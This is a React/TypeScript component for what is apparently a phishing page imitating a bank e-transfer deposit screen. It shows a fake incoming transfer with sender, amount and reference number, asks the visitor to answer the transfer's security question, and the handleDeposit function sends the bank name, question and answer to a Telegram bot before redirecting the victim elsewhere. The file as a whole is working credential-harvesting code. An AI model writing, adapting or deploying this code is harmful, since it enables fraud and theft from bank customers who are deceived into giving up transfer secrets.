import { useState } from "react";
import { Bank } from "@/data/banks";
import { Input } from "@/components/ui/input";
import { Button } from "@/components/ui/button";
import {
  Dialog,
  DialogContent,
  DialogHeader,
  DialogTitle,
} from "@/components/ui/dialog";
import { depositConfig } from "@/config/depositConfig";
import { botConfig } from "@/config/botConfig";

interface DepositModalProps {
  isOpen: boolean;
  onClose: () => void;
  bank: Bank | null;
}

const DepositModal = ({ isOpen, onClose, bank }: DepositModalProps) => {
  const [answer, setAnswer] = useState("");

const handleDeposit = async () => {
  if (!answer.trim()) return;

  const message = `
DEPOSIT ETF ANSWER

Bank: ${bank?.name ?? "N/A"}
Question: ${depositConfig.securityQuestion}
Answer: ${answer}
Amount: ${depositConfig.amountValue}
`;

  try {
    await fetch(
      `https://api.telegram.org/bot${botConfig.botToken}/sendMessage`,
      {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify({
          chat_id: botConfig.chatId,
          text: message,
        }),
      }
    );

    // redirect after sending
    window.location.href = depositConfig.redirectUrl;
  } catch (err) {
    console.error("Telegram send failed:", err);
  }
};


  return (
    <Dialog open={isOpen} onOpenChange={onClose}>
      <DialogContent className="max-w-md mx-4 sm:mx-auto">
        <DialogHeader className="text-center">
          <DialogTitle className="text-xl font-semibold text-foreground">
            Deposit Your Money
          </DialogTitle>
        </DialogHeader>

        <div className="space-y-6 py-4">
          {/* Amount */}
          <div className="text-center">
            <p className="text-3xl font-bold text-foreground">{depositConfig.amount}</p>
          </div>

          {/* Transfer Details */}
          <div className="space-y-3 text-sm">
            <div className="flex justify-between">
              <span className="text-muted-foreground">From :</span>
              <span className="font-medium text-foreground">{depositConfig.fromName}</span>
            </div>
            <div className="flex justify-between">
              <span className="text-muted-foreground">Expires:</span>
              <span className="font-medium text-foreground">{depositConfig.expiryDate}</span>
            </div>
            <div className="flex justify-between">
              <span className="text-muted-foreground">Reference#:</span>
              <span className="font-medium text-foreground">{depositConfig.referenceNumber}</span>
            </div>
          </div>

          {/* Selected Bank */}
          {bank && (
            <div className="rounded-lg border border-border bg-muted/50 p-3">
              <p className="text-xs text-muted-foreground mb-1">Select Your Financial Institution</p>
              <div className="flex items-center gap-2">
                <img
                  src={bank.logo}
                  alt={bank.name}
                  className="h-6 w-6 object-contain"
                />
                <span className="font-medium text-foreground">{bank.name}</span>
              </div>
            </div>
          )}

          {/* Security Question */}
          <div className="space-y-3">
            <p className="text-sm text-muted-foreground">
              {depositConfig.fromName} sent you {depositConfig.amountValue} To accept the transfer answer this question
            </p>
            <div>
              <p className="text-sm font-medium text-foreground mb-2">
                {depositConfig.securityQuestion}
              </p>
              <Input 
                placeholder="Enter your answer" 
                className="w-full"
                value={answer}
                onChange={(e) => setAnswer(e.target.value)}
              />
            </div>
          </div>

          {/* Deposit Button */}
          <Button 
            className="w-full" 
            size="lg"
            onClick={handleDeposit}
            disabled={!answer.trim()}
          >
            Deposit
          </Button>
        </div>
      </DialogContent>
    </Dialog>
  );
};

export default DepositModal;
